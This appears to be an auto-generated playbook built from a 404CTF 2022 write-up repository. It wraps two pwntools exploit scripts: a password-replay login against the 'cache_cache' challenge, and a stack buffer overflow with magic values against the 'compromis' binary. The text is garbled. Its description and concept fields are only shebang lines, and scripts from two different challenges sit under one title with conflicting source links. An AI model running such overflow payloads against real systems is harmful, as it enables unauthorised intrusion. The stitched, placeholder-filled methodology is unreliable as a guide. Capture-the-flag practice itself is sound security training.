# working.exploit

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-1418BF593CA6984C`
> Repository: nobodyisnobody/write-ups
> Original path: 404CTF.2022/pwn/Cache-cache/working.exploit.py
> Source: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/404CTF.2022/pwn/Cache-cache/working.exploit.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** 404 CTF.2022
**Difficulty:** 

## Description

!/usr/bin/env python -*- coding: utf-8 -*-

## Concept

!/usr/bin/env python -*- coding: utf-8 -*-

## Objective

Use the documented working.exploit script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- working.exploit
- binary_exploitation
- Python

## Tools

python, pwntools

## Phases

### analysis: Review the documented script

!/usr/bin/env python -*- coding: utf-8 -*-

**Expected:** The script's inputs and assumptions match the target.

### exploitation: working.exploit

Run the documented working.exploit script with challenge-specific values.

```python
#!/usr/bin/env python
# -*- coding: utf-8 -*-
from pwn import *
import ctypes
import os

LIBC = ctypes.cdll.LoadLibrary('/lib/x86_64-linux-gnu/libc.so.6')

context.update(arch="amd64", os="linux")
context.log_level = 'error'

exe = ELF('./cache_cache')

host, port = "challenge.404ctf.fr", "31946"

p = remote(host,port)

q = process('./gen')
passw = q.recvuntil('\n', drop=True)
q.close()

p.sendlineafter('identité:\n', 'pipo')
p.sendlineafter('passe?\n', passw)

p.interactive()
```

**Expected:** The script produces the documented output or exploit result.

### exploitation: working.exploit

Run the documented working.exploit script with challenge-specific values.

```python
#!/usr/bin/env python
# -*- coding: utf-8 -*-
from pwn import *

context.update(arch="amd64", os="linux")
context.log_level = 'info'

exe = ELF('./compromis')

host, port = "challenge.404ctf.fr", "32458"

if args.REMOTE:
  p = remote(host,port)
else:
  p = process(exe.path)

payload = 'A'*40
payload += p32(0xdeadbeef)+p32(0xcafebebe)
p.sendline(payload)
p.interactive()
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `nobodyisnobody/write-ups`
- Path: `404CTF.2022/pwn/Cache-cache/working.exploit.py`
- Commit: `b9cec85168dd73a9e9329b44420024c64f48b8c1`
- URL: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/404CTF.2022/pwn/Cache-cache/working.exploit.py
- Source: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/404CTF.2022/pwn/Trop.facile/working.exploit.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
